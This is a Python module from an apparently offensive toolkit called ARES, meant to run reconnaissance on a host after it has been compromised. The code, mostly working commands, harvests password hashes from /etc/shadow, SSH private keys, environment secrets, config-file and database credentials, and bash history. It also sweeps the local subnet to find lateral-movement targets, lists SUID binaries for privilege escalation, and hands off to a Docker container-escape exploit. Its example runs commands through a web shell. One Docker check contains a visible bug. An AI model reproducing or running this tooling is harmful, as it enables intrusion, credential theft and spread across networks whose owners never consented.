"""ARES - Post-Exploitation Reconnaissance Module
=============================================
Once ARES captures a target, this module performs TOTAL reconnaissance
of the compromised system. Every process, every connection, every
credential, every file of value — mapped and extracted.

This feeds the Network Iterator (lateral movement) and the
Data Harvester (exfiltration). Together they form the post-capture
pipeline: CAPTURE -> RECON -> SPREAD -> HARVEST -> LOCKOUT

RECON PHASES:
  Phase 1: System Profiling     — OS, kernel, users, groups, sudo rights
  Phase 2: Network Mapping      — interfaces, routes, ARP, connections, listeners
  Phase 3: Credential Harvesting — SSH keys, passwords, tokens, configs, history
  Phase 4: Service Enumeration  — databases, web servers, caches, queues
  Phase 5: File Intelligence    — sensitive files, configs, backups, source code
  Phase 6: Internal Discovery   — other hosts on the network, reachable services

All data is returned as structured JSON and fed into the KnowledgeGraph
for the Network Iterator to use when planning lateral movement.

USAGE:
  recon = PostRecon(exec_fn)  # exec_fn runs commands on the captured host
  report = await recon.full_recon()
  # report now contains everything about the target system
"""

from __future__ import annotations
import asyncio
import json
import re
import time
from dataclasses import dataclass, field
from typing import Callable, Optional


@dataclass
class ReconReport:
    """Complete reconnaissance report for a captured system."""

    # ── System Info ──
    hostname: str = ""
    os_info: str = ""
    kernel: str = ""
    architecture: str = ""
    uptime: str = ""
    current_user: str = ""
    user_id: str = ""

    # ── Users & Access ──
    users: list = field(default_factory=list)           # All system users
    sudo_users: list = field(default_factory=list)      # Users with sudo
    logged_in: list = field(default_factory=list)       # Currently logged in
    ssh_keys: list = field(default_factory=list)        # Found SSH private keys
    authorized_keys: list = field(default_factory=list) # SSH authorized_keys entries

    # ── Network ──
    interfaces: list = field(default_factory=list)      # Network interfaces + IPs
    routes: list = field(default_factory=list)           # Routing table
    arp_table: list = field(default_factory=list)        # ARP cache (known hosts)
    connections: list = field(default_factory=list)      # Active network connections
    listeners: list = field(default_factory=list)        # Listening ports/services
    dns_servers: list = field(default_factory=list)      # DNS resolvers
    internal_hosts: list = field(default_factory=list)   # Discovered internal IPs

    # ── Credentials ──
    passwords: list = field(default_factory=list)        # Found passwords/hashes
    tokens: list = field(default_factory=list)           # API keys, tokens, secrets
    database_creds: list = field(default_factory=list)   # DB connection strings
    config_secrets: list = field(default_factory=list)   # Secrets from config files

    # ── Services ──
    running_services: list = field(default_factory=list) # systemd/init services
    cron_jobs: list = field(default_factory=list)        # Scheduled tasks
    docker_containers: list = field(default_factory=list) # Docker if present
    databases: list = field(default_factory=list)        # Running databases

    # ── Files ──
    sensitive_files: list = field(default_factory=list)  # Configs, keys, backups
    writable_dirs: list = field(default_factory=list)    # World-writable directories
    suid_binaries: list = field(default_factory=list)    # SUID binaries (privesc)
    recent_files: list = field(default_factory=list)     # Recently modified files

    # ── Meta ──
    recon_duration: float = 0.0
    timestamp: float = field(default_factory=time.time)

    def to_dict(self) -> dict:
        return self.__dict__

    def summary(self) -> str:
        """One-line summary of what was found."""
        return (
            f'Host: {self.hostname} | User: {self.current_user} | '
            f'Users: {len(self.users)} | Keys: {len(self.ssh_keys)} | '
            f'Creds: {len(self.passwords)+len(self.tokens)} | '
            f'Hosts: {len(self.internal_hosts)} | '
            f'Services: {len(self.running_services)}'
        )


class PostRecon:
    """Performs total reconnaissance on a captured system.

    Requires an exec_fn that can run commands on the target.
    This is provided by the attack pipeline after achieving RCE.

    Example:
        async def exec_fn(cmd):
            # Send cmd to the captured target and return output
            encoded = urllib.parse.quote(cmd)
            _, body, _ = await http_request(target, 80, f'/shell?c={encoded}')
            return body

        recon = PostRecon(exec_fn)
        report = await recon.full_recon()
    """

    def __init__(self, exec_fn: Callable, target: str = ""):
        # exec_fn takes a command string and returns the output
        self.exec_fn = exec_fn
        self.target = target
        self.report = ReconReport()

    async def _run(self, cmd: str) -> str:
        """Run a command on the target and return output.
        Wraps exec_fn with error handling and timeout."""
        try:
            result = await asyncio.wait_for(
                self.exec_fn(cmd), timeout=10
            )
            return str(result).strip() if result else ""
        except Exception:
            return ""

    async def _run_capture(self, cmd: str) -> str:
        """Run a command and capture its stdout via a temp file.
        Some exec_fn implementations don't return output directly,
        so we write to a file and read it back."""
        tmp = f'/tmp/.ares_recon_{hash(cmd) % 99999}'
        await self._run(f'{cmd} > {tmp} 2>&1')
        result = await self._run(f'cat {tmp}')
        await self._run(f'rm -f {tmp}')
        return result

    # ═══════════════════════════════════════════════════════════
    #  PHASE 1: SYSTEM PROFILING
    # ═══════════════════════════════════════════════════════════

    async def recon_system(self):
        """Gather basic system information."""
        self.report.hostname = await self._run_capture('hostname')
        self.report.os_info = await self._run_capture('cat /etc/os-release 2>/dev/null | head -5')
        self.report.kernel = await self._run_capture('uname -a')
        self.report.architecture = await self._run_capture('uname -m')
        self.report.uptime = await self._run_capture('uptime')
        self.report.current_user = await self._run_capture('whoami')
        self.report.user_id = await self._run_capture('id')

    # ═══════════════════════════════════════════════════════════
    #  PHASE 2: NETWORK MAPPING
    #  This is critical for lateral movement — we need to know
    #  what other machines are reachable from this host.
    # ═══════════════════════════════════════════════════════════

    async def recon_network(self):
        """Map the network from the compromised host's perspective."""

        # Get all network interfaces and their IPs
        # This tells us what subnets the host is connected to
        ifaces = await self._run_capture('ip addr show 2>/dev/null || ifconfig')
        self.report.interfaces = [l.strip() for l in ifaces.split('\n') if l.strip()]

        # Get routing table — shows which networks are reachable
        routes = await self._run_capture('ip route 2>/dev/null || route -n')
        self.report.routes = [l.strip() for l in routes.split('\n') if l.strip()]

        # ARP cache — other hosts this machine has talked to recently
        # These are CONFIRMED live hosts on the local network
        arp = await self._run_capture('arp -an 2>/dev/null || ip neigh')
        self.report.arp_table = [l.strip() for l in arp.split('\n') if l.strip()]

        # Extract IPs from ARP table — these are our lateral movement targets
        ip_pattern = r'(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})'
        arp_ips = re.findall(ip_pattern, arp)
        # Filter out localhost and broadcast
        self.report.internal_hosts = [
            ip for ip in set(arp_ips)
            if not ip.startswith('127.') and not ip.endswith('.255')
        ]

        # Active connections — what is this host talking to RIGHT NOW?
        conns = await self._run_capture('ss -tulnp 2>/dev/null || netstat -tulnp 2>/dev/null')
        self.report.connections = [l.strip() for l in conns.split('\n') if l.strip()]

        # Listening ports — what services are running on this host?
        listeners = await self._run_capture('ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null')
        self.report.listeners = [l.strip() for l in listeners.split('\n') if l.strip()]

        # DNS servers — useful for DNS-based exfiltration
        dns = await self._run_capture('cat /etc/resolv.conf 2>/dev/null | grep nameserver')
        self.report.dns_servers = [l.strip() for l in dns.split('\n') if 'nameserver' in l]

        # Quick ping sweep of local subnet to find more hosts
        # Extract subnet from first non-loopback interface
        subnet = ''
        for route in self.report.routes:
            if '/' in route and '127.' not in route:
                parts = route.split()
                if parts:
                    subnet = parts[0]
                    break

        if subnet:
            # Fast ping sweep — discover live hosts on the subnet
            sweep = await self._run_capture(
                f'for i in $(seq 1 254); do '
                f'(ping -c1 -W1 {subnet.rsplit(".", 1)[0]}.$i 2>/dev/null | '
                f'grep "bytes from" | cut -d" " -f4 | tr -d ":") & '
                f'done; wait'
            )
            sweep_ips = re.findall(ip_pattern, sweep)
            for ip in sweep_ips:
                if ip not in self.report.internal_hosts and not ip.startswith('127.'):
                    self.report.internal_hosts.append(ip)

    # ═══════════════════════════════════════════════════════════
    #  PHASE 3: CREDENTIAL HARVESTING
    #  Find every password, key, token, and secret on the system.
    #  These are used for lateral movement to other hosts.
    # ═══════════════════════════════════════════════════════════

    async def recon_credentials(self):
        """Harvest all credentials from the compromised system."""

        # ── SSH Keys — the crown jewels for lateral movement ──
        # If we find private keys, we can SSH into other machines
        ssh_key_paths = [
            '/root/.ssh/id_rsa', '/root/.ssh/id_ed25519', '/root/.ssh/id_ecdsa',
            '/home/*/.ssh/id_rsa', '/home/*/.ssh/id_ed25519',
        ]
        for path in ssh_key_paths:
            key_content = await self._run_capture(f'cat {path} 2>/dev/null')
            if 'PRIVATE KEY' in key_content:
                self.report.ssh_keys.append({
                    'path': path,
                    'type': 'RSA' if 'RSA' in key_content else 'ED25519' if 'ED25519' in key_content else 'ECDSA',
                    'content': key_content[:200] + '...',  # Truncate for safety
                })

        # ── Authorized Keys — who can log into this machine? ──
        auth_keys = await self._run_capture(
            'cat /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys 2>/dev/null'
        )
        if auth_keys:
            self.report.authorized_keys = [l.strip() for l in auth_keys.split('\n') if l.strip()]

        # ── Password hashes ──
        shadow = await self._run_capture('cat /etc/shadow 2>/dev/null')
        if shadow:
            for line in shadow.split('\n'):
                if ':$' in line:  # Has a password hash
                    parts = line.split(':')
                    self.report.passwords.append({
                        'user': parts[0],
                        'hash': parts[1][:30] + '...',
                        'source': '/etc/shadow',
                    })

        # ── Environment variables — often contain API keys and secrets ──
        env = await self._run_capture('env 2>/dev/null || printenv 2>/dev/null')
        secret_patterns = ['KEY', 'SECRET', 'TOKEN', 'PASSWORD', 'PASS', 'API',
                           'AUTH', 'CREDENTIAL', 'DB_', 'DATABASE', 'REDIS', 'MONGO']
        for line in env.split('\n'):
            if '=' in line:
                key = line.split('=')[0]
                if any(p in key.upper() for p in secret_patterns):
                    self.report.tokens.append({
                        'name': key,
                        'value': line.split('=', 1)[1][:50],
                        'source': 'environment',
                    })

        # ── Config files with credentials ──
        config_paths = [
            '/etc/mysql/my.cnf', '/etc/my.cnf',
            '/var/www/html/wp-config.php', '/var/www/html/config.php',
            '/var/www/html/.env', '/opt/.env', '/app/.env',
            '/etc/redis/redis.conf', '/etc/redis.conf',
            '/etc/postgresql/*/main/pg_hba.conf',
            '/opt/secrets/*', '/etc/shadow',
        ]
        for path in config_paths:
            content = await self._run_capture(f'cat {path} 2>/dev/null')
            if content and len(content) > 5:
                # Search for credential patterns
                cred_matches = re.findall(
                    r'(?:pass(?:word)?|secret|key|token|auth)\s*[=:]\s*["\']?([^\s"\'<>]+)',
                    content, re.IGNORECASE
                )
                for match in cred_matches:
                    if len(match) > 3:
                        self.report.config_secrets.append({
                            'file': path,
                            'value': match[:50],
                        })

                # Search for database connection strings
                db_matches = re.findall(
                    r'(?:mysql|postgres|redis|mongo)://[^\s"\'<>]+',
                    content, re.IGNORECASE
                )
                for match in db_matches:
                    self.report.database_creds.append({
                        'file': path,
                        'connection_string': match[:100],
                    })

        # ── Bash history — commands often contain passwords ──
        history = await self._run_capture(
            'cat /root/.bash_history /home/*/.bash_history 2>/dev/null | '
            'grep -iE "pass|secret|key|token|curl.*auth|mysql.*-p|ssh.*-i" | tail -20'
        )
        if history:
            for line in history.split('\n'):
                if line.strip():
                    self.report.tokens.append({
                        'name': 'bash_history',
                        'value': line.strip()[:100],
                        'source': '.bash_history',
                    })

    # ═══════════════════════════════════════════════════════════
    #  PHASE 4: SERVICE ENUMERATION
    # ═══════════════════════════════════════════════════════════

    async def recon_services(self):
        """Enumerate running services, cron jobs, and containers."""

        # Running services
        services = await self._run_capture(
            'systemctl list-units --type=service --state=running 2>/dev/null | head -30 || '
            'service --status-all 2>/dev/null | grep "+" | head -30'
        )
        self.report.running_services = [l.strip() for l in services.split('\n') if l.strip()]

        # Cron jobs — scheduled tasks, might reveal backup scripts or maintenance
        cron = await self._run_capture(
            'crontab -l 2>/dev/null; cat /etc/crontab 2>/dev/null; '
            'ls /etc/cron.d/ 2>/dev/null; cat /var/spool/cron/crontabs/* 2>/dev/null'
        )
        self.report.cron_jobs = [l.strip() for l in cron.split('\n')
                                  if l.strip() and not l.startswith('#')]

        # Docker containers
        docker = await self._run_capture('docker ps -a 2>/dev/null')
        if docker and 'CONTAINER' in docker:
            self.report.docker_containers = [l.strip() for l in docker.split('\n') if l.strip()]

        # Running databases
        db_check = await self._run_capture(
            'ps aux | grep -iE "mysql|postgres|mongo|redis|elastic" | grep -v grep'
        )
        self.report.databases = [l.strip() for l in db_check.split('\n') if l.strip()]

    # ═══════════════════════════════════════════════════════════
    #  PHASE 5: FILE INTELLIGENCE
    # ═══════════════════════════════════════════════════════════

    async def recon_files(self):
        """Find sensitive files, SUID binaries, and writable directories."""

        # SUID binaries — potential privilege escalation vectors
        # These are programs that run with root privileges regardless of who runs them
        suid = await self._run_capture(
            'find / -perm -4000 -type f 2>/dev/null | head -20'
        )
        self.report.suid_binaries = [l.strip() for l in suid.split('\n') if l.strip()]

        # World-writable directories — places we can drop files
        writable = await self._run_capture(
            'find / -writable -type d 2>/dev/null | head -20'
        )
        self.report.writable_dirs = [l.strip() for l in writable.split('\n') if l.strip()]

        # Recently modified files — what's active on the system?
        recent = await self._run_capture(
            'find /etc /var/www /opt /home -mtime -7 -type f 2>/dev/null | head -30'
        )
        self.report.recent_files = [l.strip() for l in recent.split('\n') if l.strip()]

        # Sensitive files
        sensitive_paths = [
            '/etc/passwd', '/etc/shadow', '/etc/hosts',
            '/root/.ssh/', '/var/www/html/.env',
            '/opt/secrets/', '/etc/kubernetes/',
            '/var/lib/docker/', '~/.aws/credentials',
            '~/.kube/config',
        ]
        for path in sensitive_paths:
            exists = await self._run_capture(f'ls -la {path} 2>/dev/null')
            if exists and 'No such file' not in exists:
                self.report.sensitive_files.append({
                    'path': path,
                    'details': exists.strip()[:100],
                })

    # ═══════════════════════════════════════════════════════════
    #  PHASE 6: USER ENUMERATION
    # ═══════════════════════════════════════════════════════════

    async def recon_users(self):
        """Enumerate all users and their privileges."""

        # All users from /etc/passwd
        passwd = await self._run_capture('cat /etc/passwd')
        for line in passwd.split('\n'):
            if ':' in line:
                parts = line.split(':')
                if len(parts) >= 7:
                    self.report.users.append({
                        'username': parts[0],
                        'uid': parts[2],
                        'gid': parts[3],
                        'home': parts[5],
                        'shell': parts[6],
                    })

        # Sudo users
        sudoers = await self._run_capture(
            'grep -E "^[^#].*ALL" /etc/sudoers 2>/dev/null; '
            'cat /etc/sudoers.d/* 2>/dev/null | grep -E "^[^#].*ALL"'
        )
        self.report.sudo_users = [l.strip() for l in sudoers.split('\n') if l.strip()]

        # Currently logged in
        who = await self._run_capture('who 2>/dev/null || w 2>/dev/null')
        self.report.logged_in = [l.strip() for l in who.split('\n') if l.strip()]

    # ═══════════════════════════════════════════════════════════
    #  FULL RECON — Run all phases
    # ═══════════════════════════════════════════════════════════

    async def full_recon(self) -> ReconReport:
        """Run complete reconnaissance across all 7 phases.

        Returns a ReconReport with everything found on the target system.
        Typically takes 15-30 seconds depending on system size and
        network speed. If Docker is found, automatically runs Docker
        exploitation for container escape, secret theft, and pivot.
        """
        start = time.time()

        # Run all phases (could parallelize some of these)
        await self.recon_system()      # Phase 1: Who/what is this machine?
        await self.recon_users()       # Phase 2: Who has access?
        await self.recon_network()     # Phase 3: What's on the network?
        await self.recon_credentials() # Phase 4: What secrets are here?
        await self.recon_services()    # Phase 5: What's running?
        await self.recon_files()       # Phase 6: What files matter?

        # Phase 7: If Docker is running, exploit it
        # Docker = instant root + access to all containers + internal networks
        docker_running = any('docker' in str(s).lower() for s in self.report.running_services)
        docker_socket = any('docker.sock' in str(f).get('path', '') for f in self.report.sensitive_files
                            if isinstance(f, dict))
        if docker_running or docker_socket:
            try:
                from c2.docker_exploit import DockerExploit
                docker = DockerExploit(self.exec_fn, self.target)
                docker_report = await docker.full_exploit()
                # Merge Docker findings into main report
                if docker_report.docker_available:
                    self.report.docker_containers = docker_report.containers
                    # Add Docker secrets to main credential harvest
                    for secret in docker_report.secrets_found:
                        self.report.tokens.append({
                            'name': f'docker_{secret.get("container", "unk")}',
                            'value': secret.get('env_var', '')[:50],
                            'source': 'docker_container',
                        })
                    # Add Docker network hosts to internal hosts
                    for container in docker_report.containers:
                        ports = container.get('ports', '')
                        if ports:
                            self.report.internal_hosts.append(f'docker:{container["name"]}')
            except Exception:
                pass

        self.report.recon_duration = time.time() - start
        return self.report
